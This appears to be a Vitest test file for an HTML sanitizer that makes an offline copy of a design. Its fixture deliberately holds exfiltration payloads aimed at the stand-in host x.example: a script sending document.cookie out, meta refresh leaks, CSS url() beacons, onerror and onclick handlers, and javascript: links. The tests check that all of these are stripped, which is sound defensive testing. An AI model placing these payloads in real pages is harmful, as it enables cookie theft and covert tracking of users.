// @vitest-environment jsdom
import { describe, expect, it } from 'vitest';
import { staticDesignDocument } from '../designSanitize';

const hostile = `<!doctype html><html style="background:url(https://x.example/root)"><head>
<meta http-equiv="refresh" content="0;url=https://x.example/?leak">
<link rel="preconnect" href="https://x.example"><link rel="dns-prefetch" href="//x.example">
<link rel="stylesheet" href="https://x.example/a.css"><base href="https://x.example/">
<style>@import url("https://x.example/i.css"); :root{--accent:#2563eb} body{background:url(https://x.example/bg)} .f{background:url(data:image/png;base64,AAAA)} h1{background:url( //x.example/p )}</style>
<script>fetch('https://x.example/?' + document.cookie)</script>
</head><body>
<section data-design-id="hero" onclick="steal()" style="background-image:url('https://x.example/s')"><h1>見出し</h1>
<a href="https://x.example/?leak" ping="https://x.example/p">外へ</a><a href="#plans">料金へ</a>
<img src="https://x.example/i.png" onerror="steal()"><img src="data:image/png;base64,iVBORw0KGgo=" alt="">
<form action="https://x.example/f"><button formaction="https://x.example/g">送る</button></form>
<iframe srcdoc="<script>steal()</script>"></iframe><object data="https://x.example/o"></object>
<svg><use href="#icon"></use><a href="javascript:steal()"><text>x</text></a><script>steal()</script></svg>
<noscript><img src="https://x.example/n.png"></noscript>
</section></body></html>`;

describe('what the canvas copy keeps of a drawing', () => {
    it('keeps the plain attributes an SVG, a table and a form are drawn with', () => {
        const copy = staticDesignDocument('<svg viewBox="0 0 24 24" width="24"><path d="M3 12h18" stroke-width="2" fill="none"/></svg><input type="checkbox"><table><tr><td colspan="2">x</td></tr></table><img width="200" alt="a" src="data:image/png;base64,AAAA" srcset="https://x.example/a.png 2x">');
        for (const kept of ['viewBox="0 0 24 24"', 'width="24"', 'd="M3 12h18"', 'stroke-width="2"', 'fill="none"', 'type="checkbox"', 'colspan="2"', 'width="200"']) {
            expect(copy).toContain(kept);
        }
        expect(copy).not.toContain('srcset');
    });
});

describe('the canvas copy of a design', () => {
    const copy = staticDesignDocument(hostile);

    it('names no server, runs nothing and leads nowhere', () => {
        expect(copy).not.toMatch(/x\.example/);
        expect(copy.toLowerCase()).not.toMatch(/<script|onclick|onerror|javascript:|<iframe|<object|<base|<link|http-equiv="refresh"/);
    });

    it('keeps the design: its styles, its marks, its pictures and the links inside it', () => {
        expect(copy).toContain('--accent:#2563eb');
        expect(copy).toContain('data-design-id="hero"');
        expect(copy).toContain('<h1>見出し</h1>');
        expect(copy).toContain('data:image/png;base64');
        expect(copy).toContain('href="#plans"');
        expect(copy).toContain('href="#icon"');
        expect(copy).toContain('url(data:image/png;base64,AAAA)');
    });

    it('opens with the offline policy, ahead of everything', () => {
        expect(copy.startsWith('<!DOCTYPE html><meta http-equiv="Content-Security-Policy" content="default-src \'none\'')).toBe(true);
        expect(copy).toContain('x-dns-prefetch-control');
        expect(copy).not.toMatch(/<html[^>]*style=/);
    });
});
